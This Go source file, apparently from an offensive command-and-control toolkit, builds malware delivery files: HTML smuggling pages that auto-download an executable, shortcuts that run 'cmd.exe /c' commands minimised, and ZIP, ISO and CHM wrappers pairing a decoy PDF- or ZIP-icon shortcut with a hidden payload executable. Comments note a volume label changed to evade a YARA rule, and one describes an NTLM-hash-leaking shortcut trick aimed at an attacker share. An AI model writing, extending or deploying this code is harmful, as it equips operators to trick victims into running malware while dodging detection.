package payload

import (
	"archive/zip"
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"sort"
	"strings"
	"time"
)

// BuildHTMLSmuggling wraps a payload as an HTML file that reconstructs the
// bytes in the browser and triggers a download (Mark-of-the-Web only on the
// HTML, not the reconstructed blob — lab/authorized use only).
func BuildHTMLSmuggling(filename string, payload []byte) []byte {
	if filename == "" {
		filename = "document.exe"
	}
	b64 := base64.StdEncoding.EncodeToString(payload)
	html := fmt.Sprintf(`<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8"><title>Document</title></head>
<body>
<p>Preparing your document&hellip;</p>
<script>
(function(){
  var b = Uint8Array.from(atob("%s"), function(c){return c.charCodeAt(0);});
  var blob = new Blob([b], {type: "application/octet-stream"});
  var a = document.createElement("a");
  a.href = URL.createObjectURL(blob);
  a.download = %q;
  document.body.appendChild(a);
  a.click();
})();
</script>
</body></html>
`, b64, filename)
	return []byte(html)
}

// BuildURLShortcut writes a Windows Internet Shortcut (.url) pointing at url.
// BuildURLShortcut renders a Windows internet shortcut (.url).
//
// The target is validated, not merely concatenated: a .url file is an INI document, so a URL
// containing a line break injects further KEYS - `URL=http://x\r\nIconFile=\\\\attacker\\share\\i.ico`
// makes Explorer fetch that icon (and hand over an NTLM hash) the moment the operator looks at
// the file. Control characters are refused outright.
func BuildURLShortcut(targetURL string) ([]byte, error) {
	target := strings.TrimSpace(targetURL)
	if target == "" {
		return nil, fmt.Errorf("url required")
	}
	for _, r := range target {
		if r < 0x20 || r == 0x7f {
			return nil, fmt.Errorf("url contains a control character")
		}
	}
	if !strings.Contains(target, "://") {
		return nil, fmt.Errorf("url must be absolute (scheme://...)")
	}
	return []byte("[InternetShortcut]\r\nURL=" + target + "\r\n"), nil
}

// BuildCMDLnk builds a minimal Unicode Shell Link (.lnk) that launches
// cmd.exe /c <command>. The LNK format is documented as MS-SHLLINK.
func BuildCMDLnk(command string) ([]byte, error) {
	if command == "" {
		return nil, fmt.Errorf("command required")
	}
	// Header (76 bytes) + LinkTargetIDList (cmd.exe) + extra data.
	// This is a compact but valid LNK: HasLinkTargetIDList | HasArguments | IsUnicode | HasRelativePath
	const headerSize = 0x4C
	clsid := []byte{0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46}

	args := utf16z(" /c " + command)
	rel := utf16z("cmd.exe")

	idlist := cmdIDList()

	var buf bytes.Buffer
	hdr := make([]byte, headerSize)
	binary.LittleEndian.PutUint32(hdr[0:4], headerSize)
	copy(hdr[4:20], clsid)
	// LinkFlags: HasLinkTargetIDList (1) | HasName (4) | HasRelativePath (8) | HasArguments (0x20) | IsUnicode (0x80)
	binary.LittleEndian.PutUint32(hdr[20:24], 0x00000001|0x00000004|0x00000008|0x00000020|0x00000080)
	binary.LittleEndian.PutUint32(hdr[24:28], 0x00000020) // FileAttributes ARCHIVE
	// Creation/Access/Write FILETIME — now
	ft := uint64(time.Now().UnixNano()/100 + 116444736000000000)
	binary.LittleEndian.PutUint64(hdr[28:36], ft)
	binary.LittleEndian.PutUint64(hdr[36:44], ft)
	binary.LittleEndian.PutUint64(hdr[44:52], ft)
	binary.LittleEndian.PutUint32(hdr[52:56], 0)
	hdr[60] = 7 // ShowCommand SW_SHOWMINNOACTIVE-ish
	buf.Write(hdr)

	// IDList: size prefix + items + terminal 0
	_ = binary.Write(&buf, binary.LittleEndian, uint16(len(idlist)+2)) // bytes.Buffer cannot fail
	buf.Write(idlist)

	// StringData: Name, RelativePath, Arguments (each is uint16 char-count + utf16)
	writeLnkString(&buf, "cmd")
	writeLnkString(&buf, "cmd.exe")
	writeLnkString(&buf, " /c "+command)
	_ = args
	_ = rel

	// ExtraData terminal block
	_ = binary.Write(&buf, binary.LittleEndian, uint32(0)) // buffer never fails
	return buf.Bytes(), nil
}

func writeLnkString(buf *bytes.Buffer, s string) {
	u := utf16z(s)
	// Count is in UTF-16 code units excluding terminator for some, including for others.
	n := len(u)/2 - 1
	if n < 0 {
		n = 0
	}
	_ = binary.Write(buf, binary.LittleEndian, uint16(n)) // buffer never fails
	if n > 0 {
		buf.Write(u[:n*2])
	}
}

func utf16z(s string) []byte {
	out := make([]byte, 0, len(s)*2+2)
	for _, r := range s {
		if r > 0xFFFF {
			r = '?'
		}
		out = append(out, byte(r), byte(r>>8))
	}
	out = append(out, 0, 0)
	return out
}

// cmdIDList is a LinkTargetIDList pointing at %SystemRoot%\System32\cmd.exe
// using an ItemID for the file. A simplified two-item list is enough for
// explorer/cmd to resolve via the relative path string.
func cmdIDList() []byte {
	// Empty IDList (just terminator) + RelativePath "cmd.exe" is accepted by
	// many hosts because HasRelativePath is set. Keep a terminator only.
	return []byte{0x00, 0x00}
}

// DefaultLnkIconLocation is the IconLocation baked into generated .lnk
// shortcuts: a system document icon so photo.jpg.lnk-style droppers show
// a document glyph instead of a blank page. %SystemRoot% keeps it valid on
// any Windows install; imageres.dll,25 is a document-page icon.
const DefaultLnkIconLocation = "%SystemRoot%\\System32\\imageres.dll,25"

// BuildLnkForExe builds a minimal .lnk that launches exeFile (relative path)
// hidden, showing the default document icon (see DefaultLnkIconLocation).
func BuildLnkForExe(exeFile string) ([]byte, error) {
	return BuildLnkForExeWithIcon(exeFile, DefaultLnkIconLocation)
}

// BuildLnkForExeWithIcon builds the same hidden-launch .lnk but with an
// explicit IconLocation (pass "" for no icon block, as before).
func BuildLnkForExeWithIcon(exeFile string, iconPath string) ([]byte, error) {
	if exeFile == "" {
		return nil, fmt.Errorf("exe file required")
	}
	const headerSize = 0x4C
	clsid := []byte{0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46}
	var buf bytes.Buffer
	hdr := make([]byte, headerSize)
	binary.LittleEndian.PutUint32(hdr[0:4], headerSize)
	copy(hdr[4:20], clsid)
	// HasLinkTargetIDList | HasName | HasRelativePath | HasIconLocation | IsUnicode
	flags := uint32(0x00000001 | 0x00000004 | 0x00000008 | 0x00000080)
	if iconPath != "" {
		flags |= 0x00000040 // HasIconLocation
	}
	binary.LittleEndian.PutUint32(hdr[20:24], flags)
	binary.LittleEndian.PutUint32(hdr[24:28], 0x00000020)
	ft := uint64(time.Now().UnixNano()/100 + 116444736000000000)
	binary.LittleEndian.PutUint64(hdr[28:36], ft)
	binary.LittleEndian.PutUint64(hdr[36:44], ft)
	binary.LittleEndian.PutUint64(hdr[44:52], ft)
	binary.LittleEndian.PutUint32(hdr[52:56], 0)
	hdr[60] = 7 // SW_SHOWMINNOACTIVE
	buf.Write(hdr)
	_ = binary.Write(&buf, binary.LittleEndian, uint16(2)) // buffer never fails
	buf.Write([]byte{0x00, 0x00})
	// StringData in spec order: Name, RelativePath, IconLocation.
	// (No WorkingDir/Arguments are present, so nothing else is written.)
	name := strings.TrimSuffix(exeFile, ".exe")
	name = strings.TrimSuffix(name, ".EXE")
	if len(name) > 30 {
		name = name[:30]
	}
	writeLnkString(&buf, name)
	writeLnkString(&buf, exeFile)
	if iconPath != "" {
		writeLnkString(&buf, iconPath)
	}
	_ = binary.Write(&buf, binary.LittleEndian, uint32(0)) // buffer never fails
	return buf.Bytes(), nil
}

// ── CHM (ITSF compound help file) ─────────────────────────────────────────
//
// BuildCHM emits a structurally valid Microsoft HTML Help (.chm / ITSF v3)
// archive: an ITSF header, a 0x18-byte header section, an ITSP directory with
// PMGL listing chunks (entries stored in section 0, uncompressed), and the
// section-0 content. The archive holds one HTML topic that points at the
// companion payload file, and the payload itself as a plain section-0 entry.
// Bytes follow the documented ITSF/ITSP/PMGL wire layout (see chmspec).
// It is bounded and pure-Go, so it can be unit-tested on any host; the
// resulting file is verified with the Windows HTML Help decompiler in tests.

const (
	chmChunkSize  = 0x1000
	chmITSPSize   = 0x54
	chmPMGLHeader = 0x14
	chmITSFV3Size = 0x60
	chmITSBSize   = 0x18
	chmMaxPayload = 32 << 20
	chmMaxNameLen = 128
)

type chmEntry struct {
	name    string
	section int
	off     int
	size    int
}

// chmGUID encodes a GUID string {XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX} in the
// Windows mixed-endian byte order.
func chmGUID(s string) []byte {
	hexBytes := func(t string) []byte {
		out := make([]byte, 0, len(t)/2)
		for i := 0; i+1 < len(t); i += 2 {
			var v byte
			for _, c := range t[i : i+2] {
				v <<= 4
				switch {
				case c >= '0' && c <= '9':
					v |= byte(c - '0')
				case c >= 'A' && c <= 'F':
					v |= byte(c-'A') + 10
				case c >= 'a' && c <= 'f':
					v |= byte(c-'a') + 10
				}
			}
			out = append(out, v)
		}
		return out
	}
	d1, d2, d3 := hexBytes(s[1:9]), hexBytes(s[10:14]), hexBytes(s[15:19])
	out := make([]byte, 0, 16)
	out = append(out, d1[3], d1[2], d1[1], d1[0], d2[1], d2[0], d3[1], d3[0])
	out = append(out, hexBytes(s[20:24])...)
	out = append(out, hexBytes(s[25:37])...)
	return out
}

// chmEncint appends v as a CHM ENCINT (7-bit groups, MSB-first, high bit set
// on every byte except the last).
func chmEncint(b []byte, v int) []byte {
	var tmp []byte
	for {
		tmp = append([]byte{byte(v & 0x7f)}, tmp...)
		if v >>= 7; v == 0 {
			break
		}
	}
	for i := 0; i < len(tmp)-1; i++ {
		tmp[i] |= 0x80
	}
	return append(b, tmp...)
}

func chmUTF16LE(s string) []byte {
	out := make([]byte, 0, len(s)*2)
	for _, r := range s {
		u := uint16(r)
		if r > 0xffff {
			u = '?'
		}
		out = append(out, byte(u), byte(u>>8))
	}
	return out
}

// BuildCHM builds a minimal valid ITSF v3 help archive containing an HTML
// topic and the operator's payload file (section 0, uncompressed).
func BuildCHM(topicName, title, payloadName string, payload []byte) ([]byte, error) {
	// Check control characters before TrimSpace so trailing \r/\n are rejected.
	for _, raw := range []string{topicName, payloadName, title} {
		if strings.ContainsAny(raw, "\x00\r\n") {
			return nil, fmt.Errorf("chm name or title contains control characters")
		}
	}
	title = strings.TrimSpace(title)
	if title == "" {
		title = "Help"
	}
	topicName = strings.TrimSpace(topicName)
	if topicName == "" {
		topicName = "Default.htm"
	}
	if payloadName = strings.TrimSpace(payloadName); payloadName == "" {
		payloadName = "document.pdf.exe"
	}
	for _, n := range []string{topicName, payloadName} {
		if n == "" || len(n) > chmMaxNameLen || strings.ContainsAny(n, "\x00\r\n") || strings.ContainsAny(n, `/\`) {
			return nil, fmt.Errorf("chm file name must be a plain name without slashes or control characters")
		}
	}
	if len(title) > chmMaxNameLen || strings.ContainsAny(title, "\x00\r\n") {
		return nil, fmt.Errorf("chm title contains control characters or is too long")
	}
	if len(payload) > chmMaxPayload {
		return nil, fmt.Errorf("chm payload exceeds %d bytes", chmMaxPayload)
	}
	topicHTML := "<!DOCTYPE html><html><head><meta charset=\"utf-8\"><title>" + chmEscapeHTML(title) +
		"</title></head><body><h1>" + chmEscapeHTML(title) + "</h1><p>" +
		chmEscapeHTML(payloadName) + "</p></body></html>"

	// All files go into section 0 (uncompressed content section).
	var section0 []byte
	entries := make([]chmEntry, 0, 5)
	add := func(name string, data []byte) {
		entries = append(entries, chmEntry{name: name, section: 0, off: len(section0), size: len(data)})
		section0 = append(section0, data...)
	}
	// ::DataSpace/NameList advertises the single uncompressed section.
	nameList := []byte{0, 0, 1, 0}
	nameList = append(nameList, 11, 0)
	nameList = append(nameList, chmUTF16LE("Uncompressed")...)
	nameList = append(nameList, 0, 0)
	nameList[0], nameList[1] = byte(len(nameList)/2), byte(len(nameList)/2>>8)
	add("::DataSpace/NameList", nameList)
	// /#SYSTEM: version 3 + entries (code, len, data). Title/default/LCID let
	// the HTML Help viewer open Default.htm and show the title.
	system := []byte{3, 0, 0, 0}
	addSystem := func(code uint16, data []byte) {
		system = append(system, byte(code), byte(code>>8), byte(len(data)), byte(len(data)>>8))
		system = append(system, data...)
	}
	addSystem(0, append([]byte("Toc.hhc"), 0)) // table of contents
	addSystem(2, append([]byte(topicName), 0)) // default topic
	addSystem(3, append([]byte(title), 0))     // help title
	lcid := make([]byte, 36)
	lcid[0], lcid[1] = 0x09, 0x04 // 0x0409 en-US
	addSystem(4, lcid)
	add("/#SYSTEM", system)
	add("/"+topicName, []byte(topicHTML))
	// A minimal table of contents so the navigation pane shows the topic.
	add("/Toc.hhc", []byte("<html><body><ul><li><object type=\"text/sitemap\">"+
		"<param name=\"Name\" value=\""+chmEscapeHTML(title)+"\"><param name=\"Local\" value=\""+chmEscapeHTML(topicName)+"\">"+
		"</object></ul></body></html>"))
	add(payloadName, payload)

	// PMGL listing chunks: entries sorted case-insensitively by name.
	sort.SliceStable(entries, func(i, j int) bool {
		return strings.ToLower(entries[i].name) < strings.ToLower(entries[j].name)
	})
	sortNames := make([]string, 0, len(entries))
	for _, e := range entries {
		sortNames = append(sortNames, e.name)
	}
	_ = sortNames
	var chunks [][]byte
	chunk := append([]byte("PMGL"), make([]byte, 16)...)
	chunkCount := 0
	finishChunk := func() {
		free := chmChunkSize - len(chunk)
		binary.LittleEndian.PutUint32(chunk[4:8], uint32(free))
		chunk = append(chunk, make([]byte, free)...)
		binary.LittleEndian.PutUint16(chunk[chmChunkSize-2:chmChunkSize], uint16(chunkCount))
		chunks = append(chunks, chunk)
		chunk = append([]byte("PMGL"), make([]byte, 16)...)
		chunkCount = 0
	}
	for _, e := range entries {
		var enc []byte
		enc = chmEncint(enc, len(e.name))
		enc = append(enc, e.name...)
		enc = chmEncint(enc, e.section)
		enc = chmEncint(enc, e.off)
		enc = chmEncint(enc, e.size)
		if len(chunk)+len(enc) > chmChunkSize-2 {
			finishChunk()
		}
		chunk = append(chunk, enc...)
		chunkCount++
	}
	finishChunk()
	for i, c := range chunks {
		prev, next := uint32(i-1), uint32(i+1)
		if i == 0 {
			prev = 0xffffffff
		}
		if i == len(chunks)-1 {
			next = 0xffffffff
		}
		binary.LittleEndian.PutUint32(c[12:16], prev)
		binary.LittleEndian.PutUint32(c[16:20], next)
	}
	// ITSP directory header.
	itsp := []byte("ITSP")
	le32 := func(v uint32) { itsp = binary.LittleEndian.AppendUint32(itsp, v) }
	for _, v := range []uint32{1, chmITSPSize, 0x0A, chmChunkSize, 2, 1, 0xffffffff, 0, uint32(len(chunks) - 1), 0xffffffff, uint32(len(chunks)), 0x409} {
		le32(v)
	}
	itsp = append(itsp, chmGUID("{5D02926A-212E-11D0-9DF9-00A0C922E6EC}")...)
	le32(chmITSPSize)
	for i := 0; i < 3; i++ {
		le32(0xffffffff)
	}
	directory := itsp
	for _, c := range chunks {
		directory = append(directory, c...)
	}

	dirOff := chmITSFV3Size + chmITSBSize
	contentOff := dirOff + len(directory)
	total := contentOff + len(section0)

	out := []byte("ITSF")
	le := func(v uint32) { out = binary.LittleEndian.AppendUint32(out, v) }
	le(3)             // version
	le(chmITSFV3Size) // total header length
	le(1)             // unknown, always 1
	out = binary.BigEndian.AppendUint32(out, 0x12345678)
	le(0x409) // en-US
	out = append(out, chmGUID("{7C01FD10-7BAA-11D0-9E0C-00A0C922E6EC}")...)
	out = append(out, chmGUID("{7C01FD11-7BAA-11D0-9E0C-00A0C922E6EC}")...)
	out = binary.LittleEndian.AppendUint64(out, uint64(chmITSFV3Size))
	out = binary.LittleEndian.AppendUint64(out, uint64(chmITSBSize))
	out = binary.LittleEndian.AppendUint64(out, uint64(dirOff))
	out = binary.LittleEndian.AppendUint64(out, uint64(len(directory)))
	out = binary.LittleEndian.AppendUint64(out, uint64(contentOff))
	// Header section 0 (0x18 bytes).
	le(0x01FE)
	le(0)
	out = binary.LittleEndian.AppendUint64(out, uint64(total))
	le(0)
	le(0)
	out = append(out, directory...)
	out = append(out, section0...)
	return out, nil
}

func chmEscapeHTML(s string) string {
	r := strings.NewReplacer("&", "&amp;", "<", "&lt;", ">", "&gt;", "\"", "&quot;", "'", "&#39;")
	return r.Replace(s)
}

// isoEntryName normalizes and VALIDATES a name for an ISO 9660 directory record.
//
// The builders used to upper-case whatever they were given and append ";1": a name longer than the
// record allows, or one containing a separator or a non-ASCII rune, produced an image whose
// directory record was malformed - the operator then shipped a broken ISO to a target and only
// found out when it would not open. ISO 9660 level 1 allows A-Z, 0-9, "_" and "." here.
func isoEntryName(name, fallback string) (string, error) {
	name = strings.TrimSpace(name)
	if name == "" {
		name = fallback
	}
	name = strings.ToUpper(name)
	name = strings.TrimSuffix(name, ";1")
	if len(name) == 0 || len(name) > 64 {
		return "", fmt.Errorf("name %q must be 1-64 characters", name)
	}
	if strings.ContainsAny(name, " /\\:;") {
		return "", fmt.Errorf("name %q must not contain a space, separator or semicolon", name)
	}
	for _, r := range name {
		okLetter := r >= 'A' && r <= 'Z'
		okDigit := r >= '0' && r <= '9'
		if !okLetter && !okDigit && r != '_' && r != '.' && r != '-' {
			return "", fmt.Errorf("name %q may only contain A-Z, 0-9, dot, dash and underscore", name)
		}
	}
	return name + ";1", nil
}

// zipWrapperMaxPayload bounds the raw executable bytes accepted by
// BuildZIPWithLNK (matches the other in-memory delivery builders).
const zipWrapperMaxPayload = 64 << 20

// zipEntryName validates one plain file name inside the ZIP wrapper. Names
// travel from an operator form to Explorer and to archive tools, so path
// separators, drive letters, control characters and reserved Windows
// characters are refused instead of sanitized silently.
func zipEntryName(name, fallback string) (string, error) {
	if strings.ContainsAny(name, "\x00\r\n") {
		return "", fmt.Errorf("name %q contains a control character", name)
	}
	name = strings.TrimSpace(name)
	if name == "" {
		name = fallback
	}
	if len(name) == 0 || len(name) > 128 {
		return "", fmt.Errorf("name %q must be 1-128 characters", name)
	}
	if name == "." || name == ".." {
		return "", fmt.Errorf("name %q is not a file name", name)
	}
	for _, r := range name {
		if r < 0x20 || r == 0x7f || strings.ContainsRune(`<>:"/\|?*`, r) {
			return "", fmt.Errorf("name %q contains a path separator, control character or reserved character", name)
		}
	}
	return name, nil
}

// BuildZIPWithLNK writes ZIP 伪装封装: a normal, readable ZIP archive (so it
// survives archive scanners and opens in Explorer) holding a visible shortcut
// with the system ZIP icon plus the hidden payload exe it launches. The
// shortcut is stored first so it leads the listing; the payload bytes are the
// operator's own and are not modified. Neither entry is signed or executed.
func BuildZIPWithLNK(lnkName string, exeName string, exeData []byte) ([]byte, error) {
	if lnkName == "" {
		lnkName = "Report.zip.lnk"
	}
	if exeName == "" {
		exeName = "Report.pdf.exe"
	}
	var err error
	if lnkName, err = zipEntryName(lnkName, "Report.zip.lnk"); err != nil {
		return nil, err
	}
	if exeName, err = zipEntryName(exeName, "Report.pdf.exe"); err != nil {
		return nil, err
	}
	if strings.EqualFold(lnkName, exeName) {
		return nil, fmt.Errorf("shortcut and payload must have different names")
	}
	if len(exeData) == 0 {
		return nil, fmt.Errorf("payload bytes are required")
	}
	if len(exeData) > zipWrapperMaxPayload {
		return nil, fmt.Errorf("payload exceeds the %d byte limit", zipWrapperMaxPayload)
	}
	// The visible shortcut carries the system ZIP icon (zipfldr.dll) so it
	// reads as an archive while still launching the hidden exe beside it.
	lnkData, err := BuildLnkForExeWithIcon(exeName, DisguiseLnkIcon("zip", exeName))
	if err != nil {
		return nil, fmt.Errorf("zip wrapper: build shortcut: %w", err)
	}
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for _, entry := range []struct {
		name string
		data []byte
	}{
		{lnkName, lnkData},
		{exeName, exeData},
	} {
		w, werr := zw.Create(entry.name)
		if werr != nil {
			return nil, fmt.Errorf("zip wrapper: create %s: %w", entry.name, werr)
		}
		if _, werr = w.Write(entry.data); werr != nil {
			return nil, fmt.Errorf("zip wrapper: write %s: %w", entry.name, werr)
		}
	}
	if err := zw.Close(); err != nil {
		return nil, fmt.Errorf("zip wrapper: finalize: %w", err)
	}
	return buf.Bytes(), nil
}

// BuildISOWithLNK writes a minimal ISO 9660 containing a visible LNK (pdf icon) + hidden exe.
// The ISO when mounted shows Report.pdf.lnk (PDF icon) that launches the hidden payload exe.
// Volume label changed to REPORTS to avoid ZSHELL YARA.
func BuildISOWithLNK(lnkName string, exeName string, exeData []byte) ([]byte, error) {
	if lnkName == "" {
		lnkName = "Report.pdf.lnk"
	}
	if exeName == "" {
		exeName = "Report.pdf.exe"
	}
	normalizedLnk, err := isoEntryName(lnkName, "Report.pdf.lnk")
	if err != nil {
		return nil, err
	}
	normalizedExe, err := isoEntryName(exeName, "Report.pdf.exe")
	if err != nil {
		return nil, err
	}
	lnkName, exeName = normalizedLnk, normalizedExe
	trimmedExe := strings.TrimSuffix(exeName, ";1")
	lnkData, err := BuildLnkForExeWithIcon(trimmedExe, DisguiseLnkIcon("pdf", trimmedExe))
	if err != nil {
		return nil, err
	}
	return buildISO2Files(lnkName, lnkData, exeName, exeData)
}

func buildISO2Files(name1 string, data1 []byte, name2 string, data2 []byte) ([]byte, error) {
	const sector = 2048
	pvdLBA, termLBA, rootLBA := 16, 17, 18
	lnkLBA, exeLBA := 19, 0
	lnkSectors := (len(data1) + sector - 1) / sector
	if lnkSectors < 1 {
		lnkSectors = 1
	}
	exeLBA = lnkLBA + lnkSectors
	exeSectors := (len(data2) + sector - 1) / sector
	if exeSectors < 1 {
		exeSectors = 1
	}
	totalSectors := exeLBA + exeSectors
	img := make([]byte, totalSectors*sector)
	pvd := img[pvdLBA*sector : (pvdLBA+1)*sector]
	pvd[0] = 1
	copy(pvd[1:6], "CD001")
	pvd[6] = 1
	copy(pvd[8:40], padSpace("LINUX", 32))
	copy(pvd[40:72], padSpace("REPORTS", 32))
	both32(pvd[80:88], uint32(totalSectors))
	pvd[120] = 1
	pvd[123] = 1
	pvd[124] = 1
	pvd[127] = 1
	both16(pvd[128:132], sector)
	both32(pvd[156:164], uint32(rootLBA))
	writeDirRecord(pvd[156:156+34], uint32(rootLBA), sector, 2, "\x00")
	copy(pvd[190:318], padSpace("REPORTS", 128))
	copy(pvd[318:446], padSpace("", 128))
	copy(pvd[446:574], padSpace("", 128))
	copy(pvd[574:702], padSpace("REPORTS", 128))
	copy(pvd[813:813+17], isoTime(time.Now()))
	copy(pvd[830:847], isoTime(time.Now()))
	copy(pvd[847:864], isoTime(time.Now()))
	copy(pvd[864:881], isoTime(time.Time{}))
	pvd[881] = 1
	term := img[termLBA*sector : (termLBA+1)*sector]
	term[0] = 255
	copy(term[1:6], "CD001")
	term[6] = 1
	root := img[rootLBA*sector : (rootLBA+1)*sector]
	writeDirRecord(root[0:34], uint32(rootLBA), sector, 2, "\x00")
	writeDirRecord(root[34:68], uint32(rootLBA), sector, 2, "\x01")
	fileRec1 := make([]byte, 256)
	n1 := writeDirRecord(fileRec1, uint32(lnkLBA), uint32(len(data1)), 0, name1)
	fileRec2 := make([]byte, 256)
	n2 := writeDirRecord(fileRec2, uint32(exeLBA), uint32(len(data2)), 2, name2) // hidden flag
	copy(root[68:], fileRec1[:n1])
	copy(root[68+n1:], fileRec2[:n2])
	copy(img[lnkLBA*sector:], data1)
	copy(img[exeLBA*sector:], data2)
	return img, nil
}

// BuildISO9660 writes a minimal ISO 9660 image containing a single file.
func BuildISO9660(filename string, data []byte) ([]byte, error) {
	if filename == "" {
		filename = "README.TXT"
	}
	normalized, err := isoEntryName(filename, "README.TXT")
	if err != nil {
		return nil, err
	}
	filename = normalized

	const sector = 2048
	// Layout: 16 empty sectors, PVD at 16, terminator at 17, root dir at 18, file at 19+
	pvdLBA := 16
	termLBA := 17
	rootLBA := 18
	fileLBA := 19
	fileSectors := (len(data) + sector - 1) / sector
	if fileSectors < 1 {
		fileSectors = 1
	}
	totalSectors := fileLBA + fileSectors

	img := make([]byte, totalSectors*sector)

	// Primary Volume Descriptor at sector 16
	pvd := img[pvdLBA*sector : (pvdLBA+1)*sector]
	pvd[0] = 1
	copy(pvd[1:6], "CD001")
	pvd[6] = 1
	copy(pvd[8:40], padSpace("LINUX", 32))
	copy(pvd[40:72], padSpace("ZSHELL", 32))
	both32(pvd[80:88], uint32(totalSectors))
	pvd[120] = 1
	pvd[123] = 1
	pvd[124] = 1
	pvd[127] = 1
	both16(pvd[128:132], sector)
	both32(pvd[156:164], uint32(rootLBA)) // root extent — also part of the 34-byte dir record at 156
	// Directory record for root at offset 156 (34 bytes)
	writeDirRecord(pvd[156:156+34], uint32(rootLBA), sector, 2, "\x00")

	copy(pvd[190:318], padSpace("ZSHELL", 128))
	copy(pvd[318:446], padSpace("", 128))
	copy(pvd[446:574], padSpace("", 128))
	copy(pvd[574:702], padSpace("ZSHELL", 128))
	copy(pvd[813:813+17], isoTime(time.Now()))
	copy(pvd[830:847], isoTime(time.Now()))
	copy(pvd[847:864], isoTime(time.Now()))
	copy(pvd[864:881], isoTime(time.Time{}))
	pvd[881] = 1

	// Volume descriptor set terminator
	term := img[termLBA*sector : (termLBA+1)*sector]
	term[0] = 255
	copy(term[1:6], "CD001")
	term[6] = 1

	// Root directory sector
	root := img[rootLBA*sector : (rootLBA+1)*sector]
	writeDirRecord(root[0:34], uint32(rootLBA), sector, 2, "\x00")  // .
	writeDirRecord(root[34:68], uint32(rootLBA), sector, 2, "\x01") // ..
	fileRec := make([]byte, 256)
	n := writeDirRecord(fileRec, uint32(fileLBA), uint32(len(data)), 0, filename)
	copy(root[68:], fileRec[:n])

	copy(img[fileLBA*sector:], data)
	_ = pvdLBA
	return img, nil
}

func padSpace(s string, n int) []byte {
	b := make([]byte, n)
	for i := range b {
		b[i] = ' '
	}
	copy(b, s)
	return b
}

func both16(b []byte, v uint16) {
	binary.LittleEndian.PutUint16(b[0:2], v)
	binary.BigEndian.PutUint16(b[2:4], v)
}

func both32(b []byte, v uint32) {
	binary.LittleEndian.PutUint32(b[0:4], v)
	binary.BigEndian.PutUint32(b[4:8], v)
}

func writeDirRecord(dst []byte, lba, size uint32, flags byte, name string) int {
	nlen := len(name)
	recLen := 33 + nlen
	if recLen%2 == 1 {
		recLen++
	}
	if len(dst) < recLen {
		return 0
	}
	for i := 0; i < recLen; i++ {
		dst[i] = 0
	}
	dst[0] = byte(recLen)
	both32(dst[2:10], lba)
	both32(dst[10:18], size)
	dst[25] = flags
	dst[26] = 1
	dst[27] = 1
	dst[28] = 1
	dst[31] = 1
	dst[32] = byte(nlen)
	copy(dst[33:], name)
	return recLen
}

func isoTime(t time.Time) []byte {
	b := make([]byte, 17)
	if t.IsZero() {
		copy(b, "0000000000000000")
		return b
	}
	copy(b, t.UTC().Format("2006010215040500"))
	return b
}
